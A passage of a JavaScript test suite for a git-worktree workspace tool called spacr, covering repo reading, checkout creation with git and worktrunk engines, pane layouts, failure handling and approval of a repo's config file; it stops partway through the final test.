import { afterAll, beforeAll, describe, expect, setDefaultTimeout, test } from "bun:test";
import { chmod, mkdir, mkdtemp, realpath, rm, stat, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { basename, join } from "node:path";
import { parseConfig } from "../../mods/spacr/core/config.js";
import { LIST_FIELDS } from "../../mods/spacr/core/github.js";
import { homeView, primaryAction } from "../../mods/spacr/core/home.js";
import { spaceShowing, spacesShowing } from "../../mods/spacr/core/live.js";
import { readConfig } from "../../mods/spacr/flows/config.js";
import { createSpace, makeApproved, openProject } from "../../mods/spacr/flows/create.js";
import { gitEngine } from "../../mods/spacr/flows/git-engine.js";
import { fetchRemotes, loadRepo, readChanges, readDetails } from "../../mods/spacr/flows/load.js";
import { loadPulls } from "../../mods/spacr/flows/pulls.js";
import { readRemoveChecks, removeSpace } from "../../mods/spacr/flows/remove.js";
import { findRepos, repoOfFolder } from "../../mods/spacr/flows/repos.js";
import { worktrunkEngine } from "../../mods/spacr/flows/worktrunk-engine.js";
import { INITIAL_STATE, reduce } from "../../mods/spacr/state/reducer.js";
import { FakeHost } from "../support/fake-host.js";
import { STAND_IN_GH, checkRun, writeGhAnswers } from "../support/gh.js";

const LAYOUT = JSON.stringify({
  layouts: {
    default: {
      tabs: [
        {
          name: "code",
          panes: [
            { name: "edit", command: "nvim ." },
            { name: "web", cwd: "web", split: "right", command: "make dev" },
            { split: "down", of: "edit" },
          ],
        },
        { name: "logs", panes: [{ cwd: "web" }] },
      ],
    },
  },
});
const NEVER = () => false;
const QUIET = () => undefined;
const WT_INSTALLED = Bun.which("wt") !== null;

// Every test here runs real git, which took more than Bun's 5 s default on a loaded machine.
setDefaultTimeout(30_000);

/** @type {string} */
let root;
/** @type {string} */
let main;

/**
 * The engines the flows that make and remove checkouts run with: where each
 * puts a branch's checkout of a clone, by the branch's name as a folder, and
 * what it runs to remove a checkout. worktrunk runs where it is installed,
 * as it is, with the home and config every program here gets.
 *
 * @type {{ name: string, engine: import("../../mods/spacr/flows/git-engine.js").Engine, ownFolders: boolean, checkoutOf: (clone: string, folder: string) => string, removing: (clone: string, path: string) => string[] }[]}
 *   `ownFolders`: the engine's own config says where a checkout goes, not the app's worktrees setting.
 */
const ENGINES = [
  {
    name: "git",
    engine: gitEngine,
    ownFolders: false,
    checkoutOf: (clone, folder) => join(root, "trees", basename(clone), folder),
    removing: (_clone, path) => ["git", "worktree", "remove", path],
  },
  ...(WT_INSTALLED
    ? [
        {
          name: "worktrunk",
          engine: worktrunkEngine,
          ownFolders: true,
          checkoutOf: (/** @type {string} */ clone, /** @type {string} */ folder) => `${clone}.${folder}`,
          removing: (/** @type {string} */ clone, /** @type {string} */ path) => [
            "wt",
            "-C",
            clone,
            "remove",
            path,
            "--foreground",
            "--no-delete-branch",
            "--format=json",
          ],
        },
      ]
    : []),
];

if (!WT_INSTALLED) {
  (Bun.env["CI"] === "true" ? test : test.skip)("creating and removing with the worktrunk engine: wt is not installed here", () => {
    expect(Bun.which("wt")).not.toBeNull();
  });
}

/**
 * @param {string} cwd
 * @param {string[]} args
 */
async function git(cwd, ...args) {
  const child = Bun.spawn(
    ["git", "-c", "user.name=Test", "-c", "user.email=test@example.com", "-c", "protocol.file.allow=always", ...args],
    {
      cwd,
      env: { ...Bun.env, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_SYSTEM: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" },
      stdout: "pipe",
      stderr: "pipe",
    },
  );
  const [stdout, stderr, code] = await Promise.all([new Response(child.stdout).text(), new Response(child.stderr).text(), child.exited]);
  if (code !== 0) {
    throw new Error(`git ${args.join(" ")} failed: ${stderr}`);
  }
  return stdout;
}

/**
 * A repo cloned from a bare "origin" beside it, with `main` pushed.
 *
 * @param {string} name
 * @returns {Promise<string>}  The clone's folder.
 */
async function cloned(name) {
  const origin = join(root, `${name}-origin.git`);
  const clone = join(root, name);
  await mkdir(origin);
  await git(origin, "init", "--quiet", "--bare", "--initial-branch=main");
  await git(root, "clone", "--quiet", origin, clone);
  await mkdir(join(clone, "web"));
  await writeFile(join(clone, "web", "index.txt"), "web\n");
  await git(clone, "add", ".");
  await git(clone, "commit", "--quiet", "--message=first");
  await git(clone, "push", "--quiet", "--set-upstream", "origin", "main");
  await git(clone, "remote", "set-head", "origin", "main");
  return clone;
}

/** @param {string} path */
async function exists(path) {
  try {
    await stat(path);
    return true;
  } catch {
    return false;
  }
}

/**
 * A clone with the branches the flows use, `develop` a commit ahead of
 * `main`, and `far` only on the remote.
 *
 * @param {string} name
 * @returns {Promise<string>}  The clone's folder.
 */
async function seeded(name) {
  const clone = await cloned(name);
  for (const branch of [
    "fix/login",
    "feat/index",
    "feat/refused",
    "feat/shown",
    "feat/plain",
    "feat/unseen",
    "feat/stopped",
    "feat/linked",
    "has-checkout",
  ]) {
    await git(clone, "branch", branch);
  }
  await git(clone, "switch", "--quiet", "--create", "develop");
  await writeFile(join(clone, "develop.txt"), "develop\n");
  await git(clone, "add", ".");
  await git(clone, "commit", "--quiet", "--message=on develop");
  await git(clone, "switch", "--quiet", "main");
  await git(clone, "push", "--quiet", "origin", "main:far");
  return clone;
}

beforeAll(async () => {
  root = await realpath(await mkdtemp(join(tmpdir(), "spacr-")));
  main = await seeded("app");
});

afterAll(async () => {
  await rm(root, { recursive: true, force: true });
});

/** @returns {Record<string, string>}  What a program sees for a home of its own, with none of the person's config for git or worktrunk. */
function ownHome() {
  const home = join(root, "home");
  return {
    HOME: home,
    XDG_CONFIG_HOME: join(home, ".config"),
    XDG_DATA_HOME: join(home, ".local", "share"),
    XDG_STATE_HOME: join(home, ".local", "state"),
    XDG_CACHE_HOME: join(home, ".cache"),
    WORKTRUNK_CONFIG_PATH: join(home, ".config", "worktrunk", "config.toml"),
    WORKTRUNK_SYSTEM_CONFIG_PATH: join(home, "worktrunk-system.toml"),
    GIT_CONFIG_GLOBAL: "/dev/null",
    GIT_CONFIG_SYSTEM: "/dev/null",
    GIT_CONFIG_NOSYSTEM: "1",
  };
}

/**
 * The app, whose programs on this computer get a home of their own.
 *
 * @param {string} [trees]  Where the app is set to put checkouts.
 * @param {string | null} [config]  The person's spacr/config.json.
 */
function fakeApp(trees = join(root, "trees"), config = null) {
  const app = new FakeHost();
  app.machines.set(null, ownHome());
  app.appFiles.set("settings.json", JSON.stringify({ worktrees: { directory: trees } }));
  if (config !== null) {
    app.appFiles.set("spacr/config.json", config);
  }
  return app;
}

/**
 * @param {import("../../mods/spacr/core/git.js").Repo} read
 * @param {import("../../mods/spacr/core/home.js").Source} source
 * @param {Partial<import("../../mods/spacr/flows/create.js").CreateRequest>} [more]
 * @returns {import("../../mods/spacr/flows/create.js").CreateRequest}  A create with the layout the rules pick and the repo's file read.
 */
function asked(read, source, more = {}) {
  return { repo: read, source, pull: null, layout: null, repoFile: true, replace: null, ...more };
}

/** @param {string} [folder] */
async function repo(folder = join(main, "web")) {
  const loaded = await loadRepo(fakeApp().flowHost(), folder, null);
  if (!loaded.ok || loaded.value === null) {
    throw new Error("The test repo could not be read.");
  }
  return loaded.value;
}

/**
 * @param {FakeHost} app
 * @param {string} folder
 * @returns {Promise<string>}  The id of a space opened on the folder.
 */
async function openSpace(app, folder) {
  const opened = await app.flowHost().command("space.new", { folder, machine: "", focus: false }, (now) => now.spaces.at(-1)?.id);
  if (!opened.ok) {
    throw new Error("The fake app did not open a space.");
  }
  return opened.value;
}

describe("reading", () => {
  test("a repo read from a folder inside it gives its checkouts, its local branches and the ones only on a remote", async () => {
    expect(await repo()).toMatchObject({
      machine: null,
      main,
      name: "app",
      defaultBranch: "main",
      checkouts: [{ path: main, branch: "main", missing: false, locked: null }],
    });
    const { branches } = await repo();
    expect(branches.map(({ name, remote }) => `${remote ?? "local"} ${name}`)).toEqual([
      "local develop",
      "local feat/index",
      "local feat/linked",
      "local feat/plain",
      "local feat/refused",
      "local feat/shown",
      "local feat/stopped",
      "local feat/unseen",
      "local fix/login",
      "local has-checkout",
      "local main",
      "origin far",
    ]);
    expect(branches.find(({ name }) => name === "develop")).toMatchObject({ author: "Test" });
  });

  test("a repo with no remote takes its default branch from its main checkout", async () => {
    const alone = join(root, "alone");
    await mkdir(alone);
    await git(alone, "init", "--quiet", "--initial-branch=trunk");
    await git(alone, "commit", "--quiet", "--allow-empty", "--message=first");
    expect(await repo(alone)).toMatchObject({ name: "alone", defaultBranch: "trunk", branches: [{ name: "trunk", remote: null }] });
  });

  test("a folder outside git has no repo, and a folder that is not there is a failure that names the program", async () => {
    expect(await loadRepo(fakeApp().flowHost(), root, null)).toEqual({ ok: true, value: null });
    expect(await loadRepo(fakeApp().flowHost(), join(root, "nowhere"), null)).toMatchObject({
      ok: false,
      error: { kind: "program", invocation: { program: "git" }, outcome: { kind: "not-run", reason: "not-started" } },
    });
  });

  test("a repo git cannot read is a failure with git's own words, not 'no repo'", async () => {
    const broken = join(root, "broken");
    await mkdir(broken);
    await writeFile(join(broken, ".git"), "nonsense\n");
    const loaded = await loadRepo(fakeApp().flowHost(), broken, null);
    expect(loaded).toMatchObject({ ok: false, error: { kind: "program", invocation: { program: "git" }, outcome: { kind: "exited" } } });
  });

  test("a machine that is away is a failure that says so, with the core's reason", async () => {
    const app = fakeApp();
    app.outage = { kind: "not-run", reason: "machine-unreachable", why: "connection refused" };
    expect(await loadRepo(app.flowHost(), "/srv/app", "nas")).toMatchObject({
      ok: false,
      error: { kind: "program", invocation: { machine: "nas" }, outcome: { reason: "machine-unreachable", why: "connection refused" } },
    });
  });

  test("fetching brings in branches made on the remote and forgets the ones deleted there", async () => {
    const clone = await cloned("fetched");
    const origin = join(root, "fetched-origin.git");
    const host = fakeApp().flowHost();
    await git(origin, "branch", "late", "main");
    expect((await repo(clone)).branches.map(({ name }) => name)).toEqual(["main"]);
    expect(await fetchRemotes(host, await repo(clone), null)).toMatchObject({ ok: true });
    expect((await repo(clone)).branches).toMatchObject([{ name: "main" }, { name: "late", remote: "origin" }]);
    await git(origin, "branch", "--delete", "late");
    expect(await fetchRemotes(host, await repo(clone), null)).toMatchObject({ ok: true });
    expect((await repo(clone)).branches.map(({ name }) => name)).toEqual(["main"]);
  });

  test("changes and details of a checkout: what is uncommitted, its history, how far it is from the default branch, what is unpushed", async () => {
    const clone = await cloned("detailed");
    const host = fakeApp().flowHost();
    await git(clone, "switch", "--quiet", "--create", "work");
    await writeFile(join(clone, "a.txt"), "a\n");
    await git(clone, "add", ".");
    await git(clone, "commit", "--quiet", "--message=add a");
    await writeFile(join(clone, "a.txt"), "changed\n");
    await writeFile(join(clone, "new.txt"), "new\n");
    const read = await repo(clone);
    expect(await readChanges(host, read, clone)).toEqual({ ok: true, value: { changed: 1, untracked: 1 } });
    expect(await readDetails(host, gitEngine, read, { kind: "checkout", path: clone })).toMatchObject({
      ok: true,
      value: { kind: "history", commits: [{ subject: "add a" }, { subject: "first" }], ahead: 1, behind: 0, unpushed: 1 },
    });
    expect(await readDetails(host, gitEngine, read, { kind: "branch", ref: "refs/remotes/origin/main" })).toMatchObject({
      ok: true,
      value: { kind: "history", commits: [{ subject: "first" }], ahead: 0, behind: 0, unpushed: null },
    });
    expect(await readDetails(host, gitEngine, read, { kind: "new", branch: "feat/x" })).toEqual({
      ok: true,
      value: { kind: "planned", path: join(root, "trees", "detailed", "feat-x") },
    });
  });
});

describe.each(ENGINES)("creating a space with the $name engine", ({ name, engine, ownFolders, checkoutOf }) => {
  beforeAll(async () => {
    await mkdir(join(root, name));
    main = await seeded(join(name, "app"));
  });

  test("a local branch gets a checkout and a space laid out as the layout says, and the space is shown", async () => {
    const app = fakeApp(undefined, LAYOUT);
    /** @type {string[]} */
    const steps = [];
    const request = asked(await repo(), { kind: "branch", branch: "fix/login" });
    const created = await createSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER);
    const checkout = checkoutOf(main, "fix-login");

    expect(created).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "checkout", "space", "layout", "show"]);
    expect(await git(main, "worktree", "list", "--porcelain")).toContain(`worktree ${checkout}\n`);
    expect(await git(checkout, "branch", "--show-current")).toBe("fix/login\n");
    expect(app.live.spaces).toMatchObject([{ folder: checkout, machine: null, active: true, tabs: [{ name: "code" }, { name: "logs" }] }]);
    const tabNames = new Map(app.live.spaces.flatMap((space) => space.tabs.map((tab) => [tab.id, tab.name])));
    const { panes } = app.live;
    expect(panes.map(({ tab, name, cwd, focused }) => ({ tab: tabNames.get(tab), name, cwd, focused }))).toEqual([
      { tab: "code", name: "edit", cwd: checkout, focused: true },
      { tab: "logs", name: null, cwd: join(checkout, "web"), focused: false },
      { tab: "code", name: "web", cwd: checkout, focused: false },
      { tab: "code", name: null, cwd: checkout, focused: false },
    ]);
    expect(
      app.commands
        .filter(({ name }) => name === "pane.split")
        .map(({ args }) => [args["direction"], panes.findIndex((pane) => pane.pane === args["pane"])]),
    ).toEqual([
      ["right", 0],
      ["down", 0],
    ]);
    expect(app.hcCalls.map(([verb, terminal, line]) => [verb, panes.findIndex((pane) => pane.terminal === terminal), line])).toEqual([
      ["send", 0, "nvim ."],
      ["send", 2, `cd '${checkout}/web' && make dev`],
      ["send", 3, `cd '${checkout}'`],
    ]);

    steps.length = 0;
    expect(await createSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "checkout", "show"]);
    expect(app.live.spaces).toHaveLength(1);
  });

  test("a branch that is only on a remote is fetched, gets a local branch that follows it, and running it again changes nothing", async () => {
    const app = fakeApp();
    /** @type {string[]} */
    const steps = [];
    const request = asked(await repo(), { kind: "remote", remote: "origin", branch: "far", account: null });
    expect(await createSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    const checkout = checkoutOf(main, "far");
    expect(steps).toEqual(["plan", "prepare", "checkout", "space", "layout", "show"]);
    expect(await git(checkout, "branch", "--show-current")).toBe("far\n");
    expect(await git(main, "rev-parse", "--abbrev-ref", "far@{upstream}")).toBe("origin/far\n");
    expect(app.live.spaces).toMatchObject([{ folder: checkout, active: true }]);

    steps.length = 0;
    expect(await createSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "prepare", "checkout", "show"]);
    expect(app.live.spaces).toHaveLength(1);
  });

  test("a new branch starts from the base it was given", async () => {
    const app = fakeApp();
    const request = asked(await repo(), { kind: "new", branch: "topic/new", base: "develop" });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    const checkout = checkoutOf(main, "topic-new");
    expect(await git(checkout, "branch", "--show-current")).toBe("topic/new\n");
    expect(await git(main, "rev-parse", "topic/new")).toBe(await git(main, "rev-parse", "develop"));
    expect(app.live.spaces).toMatchObject([{ folder: checkout, active: true }]);
  });

  test("a new branch from a base that does not exist stops with the engine's own words, and nothing is made", async () => {
    const app = fakeApp();
    const request = asked(await repo(), { kind: "new", branch: "topic/lost", base: "no-such-base" });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "checkout", done: ["plan"], failure: { kind: "program", outcome: { kind: "exited" } }, made: null },
    });
    expect(await git(main, "branch", "--list", "topic/lost")).toBe("");
    expect(app.commands).toEqual([]);
  });

  test("a checkout that has no space gets one, and the engine is not asked to make anything", async () => {
    const app = fakeApp();
    const checkout = join(root, name, "by-hand");
    await git(main, "worktree", "add", "--quiet", checkout, "has-checkout");
    /** @type {string[]} */
    const steps = [];
    const request = asked(await repo(), { kind: "checkout", path: checkout, branch: "has-checkout" });
    expect(await createSpace(app.flowHost(), engine, request, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "space", "layout", "show"]);
    expect(app.programs).toEqual([]);
    expect(app.live.spaces).toMatchObject([{ folder: checkout, active: true }]);

    const again = fakeApp();
    const byBranch = { ...request, source: /** @type {const} */ ({ kind: "branch", branch: "has-checkout" }) };
    expect(await createSpace(again.flowHost(), engine, byBranch, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(again.programs.some((program) => program.includes("add") || program.includes("switch"))).toBe(false);
    expect(again.live.spaces).toMatchObject([{ folder: checkout }]);
  });

  test("with the folder checkouts go in behind a symlink, the space is on the path git lists, so the next open finds it", async () => {
    const real = join(root, name, "real-trees");
    const linked = join(root, name, "linked-trees");
    await mkdir(real);
    await symlink(real, linked);
    const trunkConfig = ownHome()["WORKTRUNK_CONFIG_PATH"] ?? "";
    if (ownFolders) {
      await mkdir(join(trunkConfig, ".."), { recursive: true });
      await writeFile(trunkConfig, `worktree-path = "${linked}/{{ repo }}/{{ branch | sanitize }}"\n`);
    }
    try {
      const app = ownFolders ? fakeApp() : fakeApp(linked);
      const request = asked(await repo(), { kind: "branch", branch: "feat/linked" });
      expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
      const listed = (await repo()).checkouts.find((checkout) => checkout.branch === "feat/linked")?.path ?? "";
      expect(listed).toBe(join(real, "app", "feat-linked"));
      expect(app.live.spaces).toMatchObject([{ folder: listed }]);
      const paths = (await repo()).checkouts.map((checkout) => checkout.path);
      expect(spaceShowing(app.live, null, paths, listed)?.id).toBe(app.live.spaces[0]?.id);

      expect(await createSpace(app.flowHost(), engine, { ...request, repo: await repo() }, QUIET, NEVER)).toEqual({
        ok: true,
        value: null,
      });
      expect(app.live.spaces).toHaveLength(1);
    } finally {
      if (ownFolders) {
        await rm(trunkConfig, { force: true });
      }
    }
  });

  test("a branch named like an option is refused while planning, before the engine is asked for anything", async () => {
    await git(main, "update-ref", "refs/heads/-y", "HEAD");
    try {
      const app = fakeApp();
      const request = asked(await repo(), { kind: "branch", branch: "-y" });
      expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
        ok: false,
        error: { step: "plan", done: [], failure: { kind: "option-like-branch", name: "-y", remote: null }, made: null },
      });
      const remoteOnly = asked(await repo(), { kind: "remote", remote: "origin", branch: "-y", account: null });
      expect(await createSpace(app.flowHost(), engine, remoteOnly, QUIET, NEVER)).toMatchObject({
        ok: false,
        error: { step: "plan", done: [], failure: { kind: "option-like-branch", name: "-y", remote: "origin" }, made: null },
      });
      expect(app.programs.some(([program, ...args]) => program === "wt" || args.includes("worktree") || args.includes("fetch"))).toBe(
        false,
      );
      expect(await git(main, "worktree", "list", "--porcelain")).not.toContain("branch refs/heads/-y\n");
      expect(app.commands).toEqual([]);
    } finally {
      await git(main, "update-ref", "-d", "refs/heads/-y");
    }
  });

  test("stopping ends the work before the next step, what is done stays, and running it again finishes it", async () => {
    const app = fakeApp();
    /** @type {string[]} */
    const steps = [];
    const request = asked(await repo(), { kind: "branch", branch: "feat/stopped" });
    const stopped = await createSpace(
      app.flowHost(),
      engine,
      request,
      (step) => steps.push(step),
      () => steps.includes("checkout"),
    );
    expect(stopped).toEqual({ ok: false, error: { step: "space", done: ["plan", "checkout"], failure: { kind: "stopped" }, made: null } });
    const checkout = checkoutOf(main, "feat-stopped");
    expect(await exists(checkout)).toBe(true);
    expect(app.commands).toEqual([]);

    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.live.spaces).toMatchObject([{ folder: checkout, active: true }]);
    expect((await git(main, "worktree", "list", "--porcelain")).split(`worktree ${checkout}\n`)).toHaveLength(2);
  });

  test("an app command the app refuses stops the flow, says what was already done and which space it made", async () => {
    const app = fakeApp(undefined, LAYOUT);
    app.refused.add("tab.new");
    const request = asked(await repo(), { kind: "branch", branch: "feat/refused" });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: {
        step: "layout",
        done: ["plan", "checkout", "space"],
        failure: { kind: "command-refused", name: "tab.new" },
        made: app.live.spaces[0]?.id,
      },
    });
    expect(app.live.spaces).toHaveLength(1);
  });

  test("a space that is laid out but cannot be shown is not the try's to close: trying again shows it as it is", async () => {
    const app = fakeApp(undefined, LAYOUT);
    app.refused.add("space.select");
    const request = asked(await repo(), { kind: "branch", branch: "feat/shown" });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: {
        step: "show",
        done: ["plan", "checkout", "space", "layout"],
        failure: { kind: "command-refused", name: "space.select" },
        made: null,
      },
    });
    const [space] = app.live.spaces;
    app.refused.clear();
    expect(await createSpace(app.flowHost(), engine, { ...request, repo: await repo() }, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.commands.some(({ name }) => name === "space.close")).toBe(false);
    expect(app.live.spaces).toMatchObject([{ id: space?.id, active: true, tabs: [{ name: "code" }, { name: "logs" }] }]);
  });

  test("trying again over a half-made space closes it, once its terminals have ended, and lays the space out anew", async () => {
    const app = fakeApp(undefined, LAYOUT);
    app.refused.add("tab.new");
    const request = asked(await repo(), { kind: "branch", branch: "feat/refused" });
    const failed = await createSpace(app.flowHost(), engine, request, QUIET, NEVER);
    const made = failed.ok ? null : failed.error.made;
    expect(made).toBe(app.live.spaces[0]?.id ?? "none");
    app.refused.clear();
    const before = await openSpace(app, join(root, "elsewhere"));
    expect(await createSpace(app.flowHost(), engine, { ...request, replace: made }, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.commands.filter(({ name }) => name === "space.close").map(({ args }) => args)).toEqual([{ id: made, confirmed: true }]);
    expect(app.live.spaces.map(({ id }) => id === made)).toEqual([false, false]);
    expect(app.live.spaces[0]?.id).toBe(before);
    expect(app.live.spaces[1]?.tabs.map(({ name }) => name)).toEqual(["code", "logs"]);
  });

  test("a half-made space that cannot be closed stays the failure's, so the next try closes it rather than showing it", async () => {
    const app = fakeApp(undefined, LAYOUT);
    app.refused.add("tab.new");
    const request = asked(await repo(), { kind: "branch", branch: "feat/refused" });
    const failed = await createSpace(app.flowHost(), engine, request, QUIET, NEVER);
    const made = failed.ok ? null : failed.error.made;
    app.refused.clear();
    app.refused.add("space.close");
    expect(await createSpace(app.flowHost(), engine, { ...request, replace: made }, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "space", done: ["plan", "checkout"], failure: { kind: "command-refused", name: "space.close" }, made },
    });
    app.refused.clear();
    expect(await createSpace(app.flowHost(), engine, { ...request, replace: made }, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.live.spaces.map(({ id }) => id === made)).toEqual([false]);
    expect(app.live.spaces[0]?.tabs.map(({ name }) => name)).toEqual(["code", "logs"]);
  });

  test("an app command whose effect never shows stops the flow instead of waiting for ever", async () => {
    const app = fakeApp(undefined, LAYOUT);
    app.withoutEffect.add("pane.split");
    const request = asked(await repo(), { kind: "branch", branch: "feat/unseen" });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "layout", done: ["plan", "checkout", "space"], failure: { kind: "command-unseen", name: "pane.split" } },
    });
    expect(app.hcCalls).toEqual([]);
  });

  test.skipIf(ownFolders)("a worktrees setting spacr cannot use stops while planning, before anything is made", async () => {
    const app = fakeApp("relative", LAYOUT);
    const request = asked(await repo(), { kind: "branch", branch: "feat/index" });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "plan", done: [], failure: { kind: "setting" }, made: null },
    });
    expect(await git(main, "worktree", "list", "--porcelain")).not.toContain("feat-index");
  });

  test("a Herdr without an app command, or an argument, the plan uses is refused while planning, before anything is made", async () => {
    for (const [name, args] of /** @type {const} */ ([
      ["tab.new", null],
      ["space.new", ["name", "folder", "machine", "focus", "argv", "task"]],
    ])) {
      const app = fakeApp(undefined, LAYOUT);
      app.appCommands = app.appCommands.flatMap((command) =>
        command.name !== name ? [command] : args === null ? [] : [{ name, args: args.map((arg) => ({ name: arg })) }],
      );
      const request = asked(await repo(), { kind: "branch", branch: "feat/index" });
      expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({
        ok: false,
        error: { step: "plan", done: [], failure: { kind: "missing-command", name, arg: args === null ? null : "tab" }, made: null },
      });
      expect(app.programs.some((program) => program.includes("add") || program.includes("switch"))).toBe(false);
      expect(app.commands).toEqual([]);
    }
  });

  test("only what the plan uses is asked of Herdr: one plain pane needs no tabs, splits, names or agents, and only trying again closes", async () => {
    const plain = JSON.stringify({ layouts: { default: { tabs: [{ panes: [{ command: "make dev" }] }] } } });
    const app = fakeApp(undefined, plain);
    const unused = ["tab.new", "pane.split", "pane.rename", "space.close"];
    app.appCommands = app.appCommands.flatMap((command) =>
      unused.includes(command.name)
        ? []
        : command.name === "space.new"
          ? [{ name: command.name, args: ["folder", "machine", "focus"].map((arg) => ({ name: arg })) }]
          : [command],
    );
    const request = asked(await repo(), { kind: "branch", branch: "feat/plain" });
    expect(await createSpace(app.flowHost(), engine, { ...request, replace: "s-gone" }, QUIET, NEVER)).toEqual({
      ok: false,
      error: { step: "plan", done: [], failure: { kind: "missing-command", name: "space.close", arg: null }, made: null },
    });
    expect(await createSpace(app.flowHost(), engine, request, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.hcCalls.map(([, , line]) => line)).toEqual(["make dev"]);
  });
});

describe.each(ENGINES)("layouts and the repo's file with the $name engine", ({ name, engine, checkoutOf }) => {
  const AGENTS = JSON.stringify({
    layouts: {
      default: {
        tabs: [
          {
            name: "review {{ branch }}",
            panes: [
              { name: "shell", command: "git log --reverse {{ base }}..{{ branch }}" },
              { name: "claude", split: "right", agent: "claude", args: ["--model", "opus"] },
              { name: "tests", split: "down", of: "shell", command: "echo {{ branch }}" },
            ],
          },
          {
            name: "agent",
            panes: [
              { agent: "claude", prompt: "Look at {{ branch }}" },
              { split: "down", cwd: "web" },
            ],
          },
        ],
      },
    },
  });
  const REPO_FILE = JSON.stringify({ layouts: { repo: { tabs: [{ panes: [{ command: "make dev" }] }] } }, rules: [{ layout: "repo" }] });

  beforeAll(async () => {
    await mkdir(join(root, name), { recursive: true });
  });

  /**
   * A clone of its own, with `.spacr.json` in its main checkout when there is text for one.
   *
   * @param {string} folder
   * @param {string | Uint8Array | null} file
   */
  async function withFile(folder, file) {
    const clone = await cloned(join(name, folder));
    await git(clone, "branch", "work");
    if (file !== null) {
      await writeFile(join(clone, ".spacr.json"), file);
    }
    return repo(clone);
  }

  test("agents can be in any pane: a tab's first is started by the app with its first message, the others are typed", async () => {
    const app = fakeApp(undefined, AGENTS);
    const read = await withFile("agents", null);
    const checkout = checkoutOf(read.main, "work");
    expect(await createSpace(app.flowHost(), engine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
    expect(app.commands.filter(({ name }) => name === "space.new" || name === "tab.new").map(({ args }) => args)).toEqual([
      { folder: checkout, tab: "review work", machine: "", focus: false },
      { folder: checkout, name: "agent", argv: ["claude"], task: "Look at work", space: app.live.spaces[0]?.id, focus: false },
    ]);
    const { panes } = app.live;
    expect(app.hcCalls.map(([verb, terminal, line]) => [verb, panes.findIndex((pane) => pane.terminal === terminal), line])).toEqual([
      ["send", 0, "git log --reverse 'main'..'work'"],
      ["send", 2, `cd '${checkout}' && 'claude' '--model' 'opus'`],
      ["send", 3, `cd '${checkout}' && echo 'work'`],
      ["send", 4, `cd '${checkout}/web'`],
    ]);
    expect(panes.map(({ name }) => name)).toEqual(["shell", null, "claude", "tests", null]);
  });

  test("an agent this machine doesn't have stops while planning, before git makes anything", async () => {
    const app = fakeApp(undefined, AGENTS);
    app.agents = new Map([["claude", { run: ["claude"], installed: false }]]);
    const read = await withFile("no-agent", null);
    expect(await createSpace(app.flowHost(), engine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER)).toEqual({
      ok: false,
      error: { step: "plan", done: [], failure: { kind: "agent-missing", agent: "claude", machine: null }, made: null },
    });
    expect(await git(read.main, "worktree", "list", "--porcelain")).not.toContain("refs/heads/work");
  });

  test("a repo file runs nothing until it is approved; approved, it runs; changed, it asks again; skipped, it is not read", async () => {
    const app = fakeApp();
    const read = await withFile("approved", REPO_FILE);
    const request = asked(read, { kind: "branch", branch: "work" });
    const checkout = checkoutOf(read.main, "work");
    const waiting = await createSpace(app.flowHost(), engine, request, QUIET, NEVER);
    expect(waiting).toMatchObject({
      ok: true,
      value: {
        checkout,
        layout: { name: "repo", origin: "repo", tabs: [{ pane: { start: { kind: "typed", line: "make dev" } } }] },
        repoFile: { path: join(read.main, ".spacr.json"), machine: null, text: REPO_FILE, approval: null },
      },
    });
    expect(app.commands).toEqual([]);
    expect(app.hcCalls).toEqual([]);
    expect(await git(read.main, "worktree", "list", "--porcelain")).not.toContain(checkout);

    const plan = waiting.ok ? waiting.value : null;
    if (plan === null) {
      throw new Error("No plan to approve.");
    }
    expect(await makeApproved(app.flowHost(), engine, plan, QUIET, NEVER, Date.UTC(2026, 11, 1))).toEqual({ ok: true, value: null });
    expect(app.hcCalls.map(([, , line]) => line)).toEqual(["make dev"]);
    /** @type {unknown} */
    const approvals = JSON.parse(app.appFiles.get("spacr/approvals.json") ?? "null");
    expect(approvals).toEqual({
      version: 1,
      approvals: [
        {
          machine: "",
          path: join(read.main, ".spacr.json"),
          sha256: plan.repoFile?.sha256,
          approved_at: "2026-12-01T00:00:00.000Z",
          text: REPO_FILE,
        },
      ],
    });

    const other = fakeApp();
    other.appFiles.set("spacr/approvals.json", app.appFiles.get("spacr/approvals.json") ?? "");
    await git(read.main, "branch", "work-2");
    expect(await createSpace(other.flowHost(), engine, asked(read, { kind: "branch", branch: "work-2" }), QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
